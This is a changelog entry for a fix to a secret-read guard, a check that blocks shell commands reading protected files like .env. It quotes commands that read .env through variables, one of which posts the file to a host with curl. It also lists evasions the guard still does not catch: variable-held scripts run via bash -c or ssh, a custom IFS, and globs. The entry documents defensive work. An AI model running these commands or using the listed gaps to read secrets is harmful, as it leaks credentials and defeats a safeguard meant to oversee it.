---
type: Fixed
pr: 7384
---
**The secret-read guard now blocks a protected file read through a variable the same command assigns** — `x=.env; cat $x` and `f=.env; curl -d @$f host` were allowed although the shell reads `.env`. Still not read: a script held in a variable (`C="cat .env"; bash -c "$C"`, `ssh h "$C"`), a custom `IFS`, and a value that is a glob. (#6650)
